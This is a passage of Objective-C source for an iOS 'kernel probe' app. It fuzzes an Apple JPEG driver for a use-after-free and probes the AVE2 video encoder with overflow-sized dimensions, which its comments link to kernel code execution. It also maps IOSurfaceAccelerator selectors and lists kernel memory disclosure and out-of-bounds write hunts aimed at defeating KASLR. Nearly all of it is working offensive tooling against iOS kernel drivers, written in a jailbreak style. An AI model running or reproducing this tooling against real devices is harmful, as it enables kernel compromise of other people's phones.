    // Phase B: single-field extremes (async token set -> non-blocking submit,
    // still exercises parse/queue paths; panic anywhere = hit)
    static const uint32_t EV[] = {0, 1, 0x1000,
                                  0x7fffffff, 0x80000000, 0xffffffff};
    // offsets verified vs packed AJPEGStruct (0x58 bytes)
    struct { const char *name; size_t off; } fields[] = {
        {"field_04",  4}, {"field_0C", 12}, {"field_10", 16},
        {"field_1C", 28}, {"width",    20}, {"height",   24},
        {"xOffset",  36}, {"yOffset",  40}, {"subsampling",44},
        {"flags",    32}, {"codecID",  72}, {"outWidth",76},
        {"outHeight",80}, {"field_54", 84},
    };
    char tag[64];
    for (unsigned f = 0; f < sizeof(fields)/sizeof(fields[0]); f++) {
        for (unsigned v = 0; v < sizeof(EV)/sizeof(EV[0]); v++) {
            AJPEGStruct in = base;
            // mostly SYNC now: async submits flooded codec queue (~1500 jobs)
            // -> system lag + wedged camera. 1-in-4 stays async for coverage.
            in.asyncToken = (v & 3) ? 0 : (0xB000 + f * 0x100 + v);
            *(uint32_t *)((char *)&in + fields[f].off) = EV[v];
            snprintf(tag, sizeof(tag), "fld-%s=%#x", fields[f].name, EV[v]);
            jfz_case(c, 1, &in, tag);
        }
    }
    // asyncToken / asyncToken2 / field_40 64-bit extremes
    static const uint64_t EV64[] = {0, 0xffffffffffffffffULL,
                                    0x4141414141414141ULL};
    for (unsigned v = 0; v < sizeof(EV64)/sizeof(EV64[0]); v++) {
        AJPEGStruct in = base;
        in.asyncToken = EV64[v];
        snprintf(tag, sizeof(tag), "tok=%#llx", (unsigned long long)EV64[v]);
        jfz_case(c, 1, &in, tag);
    }
    for (unsigned v = 0; v < sizeof(EV64)/sizeof(EV64[0]); v++) {
        AJPEGStruct in = base;
        in.asyncToken2 = EV64[v];
        snprintf(tag, sizeof(tag), "tok2=%#llx", (unsigned long long)EV64[v]);
        jfz_case(c, 1, &in, tag);
    }
    for (unsigned v = 0; v < sizeof(EV64)/sizeof(EV64[0]); v++) {
        AJPEGStruct in = base;
        in.field_40 = EV64[v];
        snprintf(tag, sizeof(tag), "f40=%#llx", (unsigned long long)EV64[v]);
        jfz_case(c, 1, &in, tag);
    }
    // invalid surface IDs
    for (unsigned v = 0; v < 4; v++) {
        uint32_t bad[] = {0, 1, 0xffffffff, sID + 0x10000};
        AJPEGStruct in = base;
        in.sourceID = bad[v]; in.asyncToken = 0xC000 + v;
        snprintf(tag, sizeof(tag), "badsrc=%#x", bad[v]);
        jfz_case(c, 1, &in, tag);
        in = base; in.destID = bad[v]; in.asyncToken = 0xD000 + v;
        snprintf(tag, sizeof(tag), "baddst=%#x", bad[v]);
        jfz_case(c, 1, &in, tag);
    }

    // Phase C: sync decode with plausible-but-wrong combos (decode actually runs)
    // dst formats
    static const uint32_t FMTS[] = {0x42475241, 0x41524742, 0x7230316c,
                                    0x34323076, 0x3031386c, 0x58524742};
    for (unsigned i = 0; i < sizeof(FMTS)/sizeof(FMTS[0]); i++) {
        IOSurfaceRef ds = jfz_dst_fmt(FW, FH, FMTS[i], 4);
        if (!ds) { printf("[i] 43816: fmt %#x create failed\n", FMTS[i]); continue; }
        AJPEGStruct in;
        jpeg_fill(&in, sID, IOSurfaceGetID(ds), FW, FH, 0, 0, 0);
        snprintf(tag, sizeof(tag), "sync-fmt-%#x", FMTS[i]);
        jfz_case(c, 1, &in, tag);
        CFRelease(ds);
    }
    // declared dims vs real surface mismatches (sync, capped to stay fast)
    static const uint32_t DIMV[] = {64, 512, 2048, 0};
    for (unsigned i = 0; i < sizeof(DIMV)/sizeof(DIMV[0]); i++) {
        AJPEGStruct in;
        jpeg_fill(&in, sID, dID, DIMV[i], DIMV[i], 0, 0, 0);
        snprintf(tag, sizeof(tag), "sync-dim-%u", DIMV[i]);
        jfz_case(c, 1, &in, tag);
        // declared small, out large
        jpeg_fill(&in, sID, dID, FW, FH, 0, 0, 0);
        in.outWidth = DIMV[i]; in.outHeight = DIMV[i];
        snprintf(tag, sizeof(tag), "sync-outdim-%u", DIMV[i]);
        jfz_case(c, 1, &in, tag);
    }
    // buffer-size fields plausible mismatches (sync)
    {
        uint32_t bs[] = {0, 1, 0x100, FW*FH, FW*FH*4, FW*FH*2,
                         0x7fffffff, 0xffffffff};
        for (unsigned i = 0; i < sizeof(bs)/sizeof(bs[0]); i++) {
            AJPEGStruct in = base;
            in.field_04 = bs[i];
            snprintf(tag, sizeof(tag), "sync-f04-%#x", bs[i]);
            jfz_case(c, 1, &in, tag);
            in = base; in.field_0C = bs[i];
            snprintf(tag, sizeof(tag), "sync-f0c-%#x", bs[i]);
            jfz_case(c, 1, &in, tag);
            in = base; in.field_10 = bs[i];
            snprintf(tag, sizeof(tag), "sync-f10-%#x", bs[i]);
            jfz_case(c, 1, &in, tag);
        }
    }
    // codecID sweep sync
    for (uint32_t cd = 0; cd <= 8; cd++) {
        AJPEGStruct in = base; in.codecID = cd;
        snprintf(tag, sizeof(tag), "sync-cd-%u", cd);
        jfz_case(c, 1, &in, tag);
    }
    // subsampling / offsets / flags sync combos
    for (uint32_t sub = 0; sub <= 8; sub++) {
        AJPEGStruct in = base; in.subsampling = sub;
        snprintf(tag, sizeof(tag), "sync-sub-%u", sub);
        jfz_case(c, 1, &in, tag);
    }
    for (uint32_t fl = 0; fl <= 0xff; fl += 0x55) {
        AJPEGStruct in = base; in.flags = fl;
        snprintf(tag, sizeof(tag), "sync-fl-%#x", fl);
        jfz_case(c, 1, &in, tag);
    }
    {
        uint32_t offs[] = {1, 16, FW/2, FW-1, FW, FW+1, 0x7fffffff, 0xffffffff};
        for (unsigned i = 0; i < sizeof(offs)/sizeof(offs[0]); i++) {
            AJPEGStruct in = base;
            in.xOffset = offs[i]; in.yOffset = offs[i];
            snprintf(tag, sizeof(tag), "sync-off-%#x", offs[i]);
            jfz_case(c, 1, &in, tag);
        }
    }

    // Phase D: malformed JPEG payloads — mutate src surface bytes
    {
        size_t jlen = fjpeg.length;
        NSMutableData *mut = [fjpeg mutableCopy];
        uint8_t *jb = (uint8_t *)mut.mutableBytes;
        unsigned hits = 0;
        for (unsigned it = 0; it < 80 && !g_jpeg_stop; it++) {
            // random mutations
            unsigned nmut = 1 + (arc4random() % 8);
            for (unsigned m = 0; m < nmut; m++)
                jb[arc4random() % jlen] = arc4random() & 0xff;
            if (it % 3 == 0) jb[arc4random() % jlen] ^= 0xff;
            // occasionally truncate semantics: scribble tail
            if (it % 7 == 0 && jlen > 64)
                memset(jb + jlen - 64, arc4random() & 0xff, 64);
            IOSurfaceLock(fsrc, 0, NULL);
            memcpy(IOSurfaceGetBaseAddress(fsrc), jb, jlen);
            IOSurfaceUnlock(fsrc, 0, NULL);
            AJPEGStruct in = base;
            in.asyncToken = (it % 4 == 0) ? (0xE000 + it) : 0; // 1-in-4 async
            snprintf(tag, sizeof(tag), "jpegmut-%u", it);
            jfz_case(c, 1, &in, tag);
            hits++;
            // driver queue never drains (jobs can't complete from sandbox):
            // reconnect every 24 submits in case slots are per-connection
            if ((it % 24) == 23) {
                IOServiceClose(c); c = 0;
                if (IOServiceOpen(svc, mach_task_self(), 0, &c) != KERN_SUCCESS || !c) {
                    printf("[i] 43816: reconnect failed, stopping jpegmut\n");
                    break;
                }
                sum_line("jpeg: conn recycled at it=%u", it);
            }
            if (it % 50 == 49) { // restore pristine jpeg
                IOSurfaceLock(fsrc, 0, NULL);
                memcpy(IOSurfaceGetBaseAddress(fsrc), fjpeg.bytes, jlen);
                IOSurfaceUnlock(fsrc, 0, NULL);
            }
        }
        // restore
        IOSurfaceLock(fsrc, 0, NULL);
        memcpy(IOSurfaceGetBaseAddress(fsrc), fjpeg.bytes, jlen);
        IOSurfaceUnlock(fsrc, 0, NULL);
        printf("[i] 43816: jpegmut done %u iters\n", hits);
    }

    // Phase E: churn — parallel conns, random params, tight open/close
    printf("[i] 43816: churn start\n");
    g_jpeg_stop = 0;
    dispatch_group_t cg = dispatch_group_create();
    for (int t = 0; t < 3; t++) {
        dispatch_group_async(cg, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            char ctag[64];
            for (int it = 0; it < 20 && !g_jpeg_stop; it++) {
                io_connect_t tc = 0;
                if (IOServiceOpen(svc, mach_task_self(), 0, &tc) != KERN_SUCCESS || !tc)
                    break;
                AJPEGStruct in = base;
                in.asyncToken = (it % 8 == 0) ? (0xF000 + it) : 0; // rare async
                in.codecID = arc4random() % 6;
                in.subsampling = arc4random() % 6;
                in.flags = arc4random() & 0xff;
                in.field_04 = arc4random();
                in.field_0C = arc4random();
                in.field_10 = arc4random();
                in.xOffset = arc4random() % (FW * 2);
                in.yOffset = arc4random() % (FH * 2);
                in.outWidth = arc4random() % (FW * 4);
                in.outHeight = arc4random() % (FH * 4);
                snprintf(ctag, sizeof(ctag), "churn-t%d-i%d", t, it);
                jfz_case(tc, 1, &in, ctag);
                if ((it & 3) == 0) IOServiceClose(tc);
                else { /* keep some open briefly */ usleep(2000); IOServiceClose(tc); }
            }
        });
    }
    dispatch_group_wait(cg, dispatch_time(DISPATCH_TIME_NOW, 120 * NSEC_PER_SEC));
    g_jpeg_stop = 1;

    IOServiceClose(c);
    CFRelease(fsrc); CFRelease(fdst);
    IOObjectRelease(svc);
    printf("[i] 43816: fuzz done\n");
    sum_line("43816 jpeg: done - kernel alive");
}
// ===== CVE-2026-64747 AppleAVE2 recon (verbatim from OurSword.m) =====
static dispatch_semaphore_t ave_sem;
static OSStatus ave_last_status = -1;

// No extern data symbols: every CFString key is a literal - VT compares
// keys by string content, and this removes the whole class of dyld
// "symbol not found" launch crashes. Only functions stay extern.
static CFStringRef VTKey(NSString *s) { return (__bridge CFStringRef)s; }
#define K_REALTIME      VTKey(@"RealTime")
#define K_REORDER       VTKey(@"AllowFrameReordering")
#define K_FPS           VTKey(@"ExpectedFrameRate")
#define K_QUALITY       VTKey(@"Quality")
#define K_ENCODER_ID    VTKey(@"EncoderID")
#define K_ENC_ID        VTKey(@"EncoderID")
#define K_ENC_NAME      VTKey(@"EncoderName")
#define K_ENC_HW        VTKey(@"IsHardwareAccelerated")
#define K_ENC_CODEC     VTKey(@"CodecType")
#define K_PIXFMT        VTKey(@"PixelFormatType")
#define K_IOSURF        VTKey(@"IOSurfaceProperties")

// Local copies of CoreMedia's invalid-time constants (kCMTimeFlags_
// ImpliedValueFlags = Valid|HasBeenRounded = 3) - avoids data imports.
static const CMTime K_CMTIME_INVALID = { .value = 0, .timescale = 0,
                                         .flags = 3, .epoch = 0 };
static const CMTimeRange K_CMTR_INVALID = { K_CMTIME_INVALID, K_CMTIME_INVALID };

extern OSStatus VTMultiPassStorageCreate(CFAllocatorRef allocator, CFURLRef fileURL,
                                         CMTimeRange timeRange, CFDictionaryRef options,
                                         VTMultiPassStorageRef *storageOut);

static void ave_output_cb(void *refcon, void *sourceFrameRefcon, OSStatus status,
                          VTEncodeInfoFlags infoFlags, CMSampleBufferRef sb)
{
    (void)refcon; (void)sourceFrameRefcon; (void)infoFlags;
    ave_last_status = status;
    if (sb) CFRelease(sb);
    if (ave_sem) dispatch_semaphore_signal(ave_sem);
}

static NSString *gHevcHwID = nil;
static NSString *gHevcAnyID = nil;

static void ave_enum_encoders(void)
{
    CFArrayRef list = NULL;
    if (VTCopyVideoEncoderList(kCFAllocatorDefault, &list) != noErr || !list) {
        printf("[i] ave: VTCopyVideoEncoderList failed\n");
        return;
    }
    NSArray *arr = (__bridge NSArray *)list;
    if (arr.count) {
        id first = arr[0];
        id keys = [first respondsToSelector:@selector(allKeys)]
                   ? [first performSelector:@selector(allKeys)] : nil;
        printf("[i] ave: enc[0] class=%s keys=%s\n",
               [[first class] description].UTF8String,
               [[keys description] description].UTF8String);
        if ([first isKindOfClass:[NSDictionary class]]) {
            for (id k in [(NSDictionary *)first allKeys]) {
                id v = [(NSDictionary *)first objectForKey:k];
                printf("[i] ave:   key=%s val=%s class=%s\n",
                       [[k description] UTF8String],
                       v ? [[v description] UTF8String] : "nil",
                       v ? [[v class] description].UTF8String : "nil");
            }
        }
    }
    for (NSDictionary *d in arr) {
        NSString *eid = d[(__bridge NSString *)K_ENC_ID];
        NSString *name = d[(__bridge NSString *)K_ENC_NAME];
        NSNumber *hw = d[(__bridge NSString *)K_ENC_HW];
        NSNumber *codec = d[(__bridge NSString *)K_ENC_CODEC];
        printf("[i] ave: enc id=%s name=%s hw=%s codec=0x%x\n",
               eid.UTF8String, name.UTF8String, [hw description].UTF8String,
               codec.unsignedIntValue);
        if (codec.unsignedIntValue == kCMVideoCodecType_HEVC) {
            if (!gHevcAnyID) gHevcAnyID = eid;
            if (hw.boolValue && ![eid.lowercaseString containsString:@"rtvc"] &&
                ![name.lowercaseString containsString:@"software"]) {
                gHevcHwID = eid;
            }
        }
    }
    printf("[i] ave: hevc hw=%s any=%s\n",
           gHevcHwID.UTF8String, gHevcAnyID.UTF8String);
    CFRelease(list);
}

static CFStringRef gKeyMPS = NULL;
static CFStringRef gKeyOBD = NULL;
static CFStringRef gKeyEQP = NULL;
static VTMultiPassStorageRef gMPS = NULL;

static CFNumberRef cfnum_sint(int32_t v)
{
    return CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt32Type, &v);
}
static CFNumberRef cfnum_bool(Boolean v)
{
    return CFNumberCreate(kCFAllocatorDefault, kCFNumberCharType, &v);
}
static CFNumberRef cfnum_double(double v)
{
    return CFNumberCreate(kCFAllocatorDefault, kCFNumberDoubleType, &v);
}

static void ave_scan_supkeys(CFDictionaryRef sup)
{
    if (!sup) return;
    NSDictionary *d = (__bridge NSDictionary *)sup;
    for (id pk in d) {
        NSString *pks = [pk description];
        CFStringRef *want = NULL;
        if ([pks rangeOfString:@"MultiPassStorage"].location != NSNotFound) want = &gKeyMPS;
        else if ([pks rangeOfString:@"OutputBitDepth"].location != NSNotFound) want = &gKeyOBD;
        else if ([pks rangeOfString:@"EnableQPModulation"].location != NSNotFound) want = &gKeyEQP;
        if (want && !*want) {
            *want = (CFStringRef)CFRetain((CFTypeRef)pk);
            printf("[i] ave:   found key %s\n", pks.UTF8String);
        }
    }
}

static void ave_setprop_log(VTCompressionSessionRef ses, CFStringRef key, CFTypeRef val,
                            const char *what)
{
    if (!key) { printf("[i] ave:   no key for %s\n", what); return; }
    OSStatus sr = VTSessionSetProperty(ses, key, val);
    printf("[i] ave:   set %s -> %d\n", what, (int)sr);
}

#define AVE_GUARD(stage_) do { \
    g_oursword_stage = stage_; \
    g_oursword_jb_thread = pthread_self(); \
    if (sigsetjmp(g_oursword_jb, 1)) { \
        g_oursword_jb_armed = 0; \
        printf("[i] ave: !!! crash survived at %s\n", stage_); \
        return -1; \
    } \
    g_oursword_jb_armed = 1; \
} while (0)
#define AVE_UNGUARD() (g_oursword_jb_armed = 0)

static void ave_log_mem(const char *tag)
{
    vm_statistics64_data_t st;
    mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
    if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
                          (host_info64_t)&st, &cnt) == KERN_SUCCESS) {
        unsigned long long free_mb =
            ((unsigned long long)st.free_count + st.inactive_count) * 16384 / 1048576;
        printf("[i] ave: mem %s free+inactive=%lluMB\n", tag, free_mb);
    }
}

static int ave_try(int w, int h, CMVideoCodecType codec, OSType pf,
                   NSDictionary *spec, int useMP, const char *tag)
{
    AVE_GUARD("create");
    printf("[i] ave: try %s %dx%d codec=0x%x pf=0x%x spec=%d mp=%d\n",
           tag, w, h, (unsigned)codec, (unsigned)pf, spec != nil, useMP);
    ave_log_mem("pre-try");
    NSDictionary *attrs = @{
        (__bridge NSString *)K_PIXFMT: @(pf),
        (__bridge NSString *)K_IOSURF: @{},
    };
    VTCompressionSessionRef ses = NULL;
    OSStatus rc = VTCompressionSessionCreate(kCFAllocatorDefault, w, h,
        codec, (__bridge CFDictionaryRef)spec, (__bridge CFDictionaryRef)attrs,
        NULL, ave_output_cb, NULL, &ses);
    printf("[i] ave:   create -> %d (%p)\n", (int)rc, ses);
    if (rc != noErr || !ses) { AVE_UNGUARD(); return 0; }

    CFTypeRef encID = NULL;
    if (VTSessionCopyProperty(ses, K_ENCODER_ID,
                              kCFAllocatorDefault, &encID) == noErr && encID) {
        printf("[i] ave:   encoderID=%s\n",
               [(__bridge id)encID description].UTF8String);
        CFRelease(encID);
    }

    if (!gKeyMPS && !gKeyOBD && !gKeyEQP) {
        CFDictionaryRef sup = NULL;
        if (VTSessionCopySupportedPropertyDictionary(ses, &sup) == noErr && sup) {
            ave_scan_supkeys(sup);
            CFRelease(sup);
        }
    }

    g_oursword_stage = "props";
    CFNumberRef f;
    f = cfnum_bool(false); ave_setprop_log(ses, K_REALTIME, f, "realtime"); CFRelease(f);
    f = cfnum_bool(true);  ave_setprop_log(ses, K_REORDER, f, "reorder"); CFRelease(f);
    f = cfnum_sint(30);    ave_setprop_log(ses, K_FPS, f, "fps"); CFRelease(f);
    f = cfnum_double(0.8); ave_setprop_log(ses, K_QUALITY, f, "quality"); CFRelease(f);

    int mpActive = 0;
    if (useMP) {
        f = cfnum_sint(10); ave_setprop_log(ses, gKeyOBD, f, "outbitdepth10"); CFRelease(f);
        f = cfnum_bool(true); ave_setprop_log(ses, gKeyEQP, f, "qpmod"); CFRelease(f);
        if (gKeyMPS && gMPS) {
            ave_setprop_log(ses, gKeyMPS, (CFTypeRef)gMPS, "multipassstorage");
            mpActive = 1;
        }
    }

    g_oursword_stage = "prepare";
    OSStatus prc = VTCompressionSessionPrepareToEncodeFrames(ses);
    printf("[i] ave:   prepare -> %d\n", (int)prc);

    // Encode is disabled entirely: the multipass encode path SIGSEGVs the
    // AppleVideoEncoder worker thread on teardown (seen on device at 1080p).
    // The kernel AVE_CalcBufSizeOf* math runs at PREPARE time - prepare-only
    // is sufficient to reach it.
    int doEncode = 0;
    if (prc == noErr && doEncode) {
        g_oursword_stage = "pixbuf";
        CVPixelBufferRef pb = NULL;
        CVReturn cv = CVPixelBufferCreate(kCFAllocatorDefault, 64, 64, pf,
                                          NULL, &pb);
        printf("[i] ave:   pixbuf64 -> %d\n", (int)cv);
        if (cv == kCVReturnSuccess && pb) {
            g_oursword_stage = "encode";
            ave_sem = dispatch_semaphore_create(0);
            ave_last_status = -1;
            VTEncodeInfoFlags flags = 0;
            if (mpActive) {
                OSStatus brc = VTCompressionSessionBeginPass(ses, NULL, &flags);
                printf("[i] ave:   beginpass -> %d\n", (int)brc);
            }
            OSStatus erc = VTCompressionSessionEncodeFrame(ses, pb,
                CMTimeMake(0, 30), K_CMTIME_INVALID, NULL, NULL, &flags);
            printf("[i] ave:   encode -> %d\n", (int)erc);
            dispatch_semaphore_wait(ave_sem,
                dispatch_time(DISPATCH_TIME_NOW, 2*NSEC_PER_SEC));
            printf("[i] ave:   cb status=%d\n", (int)ave_last_status);
            if (mpActive) {
                uint32_t more = 0;
                OSStatus evc = VTCompressionSessionEndPass(ses, NULL, &more);
                printf("[i] ave:   endpass -> %d more=%u\n", (int)evc, more);
            }
            CFRelease(pb);
        }
    }
    g_oursword_stage = "teardown";
    ave_sem = dispatch_semaphore_create(0);
    VTCompressionSessionCompleteFrames(ses, K_CMTIME_INVALID);
    dispatch_semaphore_wait(ave_sem,
        dispatch_time(DISPATCH_TIME_NOW, NSEC_PER_SEC));
    VTCompressionSessionInvalidate(ses);
    g_oursword_stage = "release";
    CFRelease(ses);
    AVE_UNGUARD();
    return 0;
}

static void ave_recon(void)
{
    ave_enum_encoders();

    // Ascending pixel count: if a huge prepare triggers jetsam (SIGKILL,
    // uncatchable) we still bank the results of every smaller try first.
    static const int dims[][2] = {
        {1920, 1080},      // control
        {8192, 8192},      // 67M
        {16384, 16384},    // 268M
        {32768, 16384},    // 536M
        {65536, 8192},     // 536M
        {46341, 11585},    // ~536M
        {64656, 8080},     // known LRB magic (522M px)
        {8080, 64656},
        {50000, 50000},    // 2.5B px
        {46341, 46341},    // 2.147B ~ INT32_MAX
        {46340, 46340},
        {65535, 32768},    // 2.147B
        {32768, 65535},
        {100000, 30000},   // 3B
    };

    NSDictionary *specHw = gHevcHwID.length ? @{
        (__bridge NSString *)K_ENC_ID: gHevcHwID,
    } : nil;
    NSDictionary *specAny = gHevcAnyID.length ? @{
        (__bridge NSString *)K_ENC_ID: gHevcAnyID,
    } : nil;

    OSType pf10 = kCVPixelFormatType_420YpCbCr10BiPlanarVideoRange;
    OSType pf8  = kCVPixelFormatType_420YpCbCr8BiPlanarFullRange;

    g_oursword_stage = "mpscreate";
    g_oursword_jb_thread = pthread_self();
    OSStatus mrc = -1;
    if (sigsetjmp(g_oursword_jb, 1) == 0) {
        g_oursword_jb_armed = 1;
        mrc = VTMultiPassStorageCreate(kCFAllocatorDefault, NULL,
            K_CMTR_INVALID, NULL, &gMPS);
        g_oursword_jb_armed = 0;
    } else {
        g_oursword_jb_armed = 0;
        printf("[i] ave: !!! crash survived at mpscreate, multipass disabled\n");
        gMPS = NULL;
    }
    printf("[i] ave: VTMultiPassStorageCreate -> %d (%p)\n", (int)mrc, gMPS);

    for (unsigned i = 0; i < sizeof(dims) / sizeof(dims[0]); i++) {
        int w = dims[i][0], h = dims[i][1];
        char tag[64];

        snprintf(tag, sizeof(tag), "hevc-hw-mp10");
        ave_try(w, h, kCMVideoCodecType_HEVC, pf10, specHw, 1, tag);

        snprintf(tag, sizeof(tag), "hevc-any-mp10");
        ave_try(w, h, kCMVideoCodecType_HEVC, pf10, specAny, 1, tag);

        snprintf(tag, sizeof(tag), "hevc-hw-10");
        ave_try(w, h, kCMVideoCodecType_HEVC, pf10, specHw, 0, tag);

        if (i < 4 || i == sizeof(dims)/sizeof(dims[0]) - 1) {
            snprintf(tag, sizeof(tag), "hevc-any-8");
            ave_try(w, h, kCMVideoCodecType_HEVC, pf8, specAny, 0, tag);
        }
    }

    printf("[i] ave: recon done\n");
    sum_line("ave 64747: recon done");
}

// ===== CVE-2026-64760 IOSurfaceAccelerator recon =====
// census: IOSurfaceRoot OPEN. 64760 = kernel state infoleak fixed 18.7.10.
// Map the userclient selector surface like ANE recon did.
static io_service_t iosvc_find(const char *name)
{
    io_iterator_t it = 0;
    if (IOServiceGetMatchingServices(kIOMainPortDefault,
            IOServiceMatching(name), &it) != KERN_SUCCESS || !it)
        return 0;
    io_service_t s = IOIteratorNext(it);
    IOObjectRelease(it);
    return s;
}

static void iosurface_accel_recon(void)
{
    printf("[i] accel: IOSurfaceAccelerator selector recon start\n");
    static const char *names[] = {
        "IOSurfaceAccelerator", "AppleIOSurfaceAccelerator",
        "IOSurfaceRoot", "IOMobileFramebuffer",
    };
    for (unsigned n = 0; n < sizeof(names)/sizeof(names[0]); n++) {
        io_service_t svc = iosvc_find(names[n]);
        if (!svc) { printf("[i] accel: %s not found\n", names[n]); continue; }
        for (uint32_t t = 0; t <= 3; t++) {
            io_connect_t c = 0;
            kern_return_t okr = IOServiceOpen(svc, mach_task_self(), t, &c);
            if (okr != KERN_SUCCESS || !c) {
                printf("[i] accel: %-28s type%u open kr=%#x\n", names[n], t, okr);
                continue;
            }
            printf("[i] accel: %-28s type%u OPEN conn=%#x - selmap\n", names[n], t, c);
            for (uint32_t sel = 0; sel <= 31; sel++) {
                uint8_t in[256]; memset(in, 0, sizeof(in));
                uint8_t out[256]; size_t osz = sizeof(out);
                kern_return_t kr = IOConnectCallStructMethod(c, sel, in, sizeof(in), out, &osz);
                if (kr != 0xe00002c2 && kr != 0xe00002bc)
                    printf("[i] accel: %-28s t%u sel%u struct kr=%#x osz=%lu\n",
                           names[n], t, sel, kr, (unsigned long)osz);
                uint64_t sc[4] = {0,1,0x1000,0xffffffff};
                uint64_t so[4] = {0}; size_t ssz = sizeof(so);
                kern_return_t sk = IOConnectCallScalarMethod(c, sel, sc, 4, so, &ssz);
                if (sk != 0xe00002c2 && sk != 0xe00002bc)
                    printf("[i] accel: %-28s t%u sel%u scalar kr=%#x so0=%llu\n",
                           names[n], t, sel, sk, (unsigned long long)so[0]);
            }
            IOServiceClose(c);
        }
        IOObjectRelease(svc);
    }
    printf("[i] accel: recon done\n");
    sum_line("accel 64760: selmap done");
}

@interface RootVC : UIViewController
- (void)copyLog;
- (UIButton *)roundedButton:(NSString *)t color:(UIColor *)c frame:(CGRect)f;
@end

@implementation RootVC
- (UIButton *)roundedButton:(NSString *)t color:(UIColor *)c frame:(CGRect)f
{
    UIButton *b = [UIButton buttonWithType:UIButtonTypeSystem];
    [b setTitle:t forState:UIControlStateNormal];
    b.titleLabel.font = [UIFont boldSystemFontOfSize:15];
    [b setTitleColor:UIColor.whiteColor forState:UIControlStateNormal];
    b.backgroundColor = c;
    b.layer.cornerRadius = 12;
    b.clipsToBounds = YES;
    b.frame = f;
    return b;
}

- (void)viewDidLoad
{
    [super viewDidLoad];
    // Dopamine-style dark background
    self.view.backgroundColor = [UIColor colorWithRed:0.10 green:0.10 blue:0.11 alpha:1];

    UILabel *title = [[UILabel alloc] initWithFrame:
        CGRectMake(0, 54, self.view.bounds.size.width, 40)];
    title.text = @"AVETest";
    title.font = [UIFont boldSystemFontOfSize:32];
    title.textColor = UIColor.whiteColor;
    title.textAlignment = NSTextAlignmentCenter;
    title.autoresizingMask = UIViewAutoresizingFlexibleWidth;
    [self.view addSubview:title];

    CGFloat bw = (self.view.bounds.size.width - 56) / 2;
    UIButton *run = [self roundedButton:@"RUN SWEEP"
                                  color:[UIColor colorWithRed:0.04 green:0.52 blue:1.0 alpha:1]
                                  frame:CGRectMake(20, 106, bw, 48)];
    [run addTarget:self action:@selector(runIPv6) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:run];

    UIButton *copy = [self roundedButton:@"COPY LOG"
                                   color:[UIColor colorWithRed:0.17 green:0.17 blue:0.18 alpha:1]
                                   frame:CGRectMake(36 + bw, 106, bw, 48)];
    [copy addTarget:self action:@selector(copyLog) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:copy];

    UILabel *st = [[UILabel alloc] initWithFrame:
        CGRectMake(0, 162, self.view.bounds.size.width, 20)];
    st.text = @"iOS 18.7.8 · A12 · kernel probe";
    st.font = [UIFont systemFontOfSize:12];
    st.textColor = [UIColor colorWithWhite:0.55 alpha:1];
    st.textAlignment = NSTextAlignmentCenter;
    st.autoresizingMask = UIViewAutoresizingFlexibleWidth;
    [self.view addSubview:st];

    // summary card - brief phase/results view
    UILabel *sumCap = [[UILabel alloc] initWithFrame:CGRectMake(20, 186, 200, 16)];
    sumCap.text = @"RESULTS";
    sumCap.font = [UIFont boldSystemFontOfSize:11];
    sumCap.textColor = [UIColor colorWithWhite:0.5 alpha:1];
    [self.view addSubview:sumCap];

    UIView *sumCard = [[UIView alloc] initWithFrame:
        CGRectMake(12, 204, self.view.bounds.size.width - 24, 190)];
    sumCard.backgroundColor = [UIColor colorWithRed:0.12 green:0.16 blue:0.20 alpha:1];
    sumCard.layer.cornerRadius = 14;
    sumCard.clipsToBounds = YES;
    [self.view addSubview:sumCard];

    gSumView = [[UITextView alloc] initWithFrame:CGRectInset(sumCard.bounds, 10, 8)];
    gSumView.editable = NO;
    gSumView.backgroundColor = UIColor.clearColor;
    gSumView.textColor = [UIColor colorWithRed:0.55 green:0.85 blue:1.0 alpha:1];
    gSumView.font = [UIFont monospacedSystemFontOfSize:11 weight:UIFontWeightMedium];
    gSumView.text = @"waiting for sweep...";
    [sumCard addSubview:gSumView];

    // raw log card (bottom, smaller)
    CGFloat cardY = 404;
    UIView *card = [[UIView alloc] initWithFrame:
        CGRectMake(12, cardY, self.view.bounds.size.width - 24,
                   self.view.bounds.size.height - cardY - 12)];
    card.backgroundColor = [UIColor colorWithRed:0.15 green:0.15 blue:0.16 alpha:1];
    card.layer.cornerRadius = 14;
    card.clipsToBounds = YES;
    card.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    [self.view addSubview:card];

    gLogView = [[UITextView alloc] initWithFrame:CGRectInset(card.bounds, 8, 8)];
    gLogView.editable = NO;
    gLogView.backgroundColor = UIColor.clearColor;
    gLogView.textColor = [UIColor colorWithRed:0.92 green:0.92 blue:0.95 alpha:1];
    gLogView.font = [UIFont monospacedSystemFontOfSize:10 weight:UIFontWeightRegular];
    gLogView.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    [card addSubview:gLogView];
}

- (void)copyLog
{
    NSString *txt = gLogBuf.length ? gLogBuf : (gLogView.text ?: @"");
    [UIPasteboard generalPasteboard].string = txt;
    printf("[i] UI: log copied to pasteboard (%lu chars)\n",
           (unsigned long)txt.length);
}

- (void)runIPv6
{
    oursword_install_crash_handlers();
    [UIApplication sharedApplication].idleTimerDisabled = YES;
    printf("[i] AVETest: slim sweep starting\n");
    sum_line("=== SWEEP START ===");
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        oursword_open_log();
        // sweep: live leads first. jpeg_uaf removed - CVE-2026-20687 fixed in 18.7.7.
        // ds_probe removed from auto-run - map_and_slide EINVAL dead end.
#define SWEEP_PHASE(fn) sum_line(">> " #fn); fn(); sum_line("<< " #fn " done")
        SWEEP_PHASE(svc_open_census);   // map reachable kernel attack surface first
        SWEEP_PHASE(decmpfs_leak);      // 113910 LZBITMAP kernel mem disclosure (KASLR!)
        SWEEP_PHASE(decmpfs_abyss);     // decmpfs bytes_read underflow -> uninit kernel pages
        SWEEP_PHASE(decmpfs_rsrc_fuzz); // ResourceFork end_offset table -> OOB write hunt
        SWEEP_PHASE(ave_recon);         // 64747 AVEVideoEncoder - app to kernel code exec
        SWEEP_PHASE(iosurface_accel_recon); // 64760 IOSurfaceAccelerator kernel state leak
        SWEEP_PHASE(jpeg_fuzz43816);    // 43816 JPEG UAF - LAST: sync cases can hang driver
#undef SWEEP_PHASE
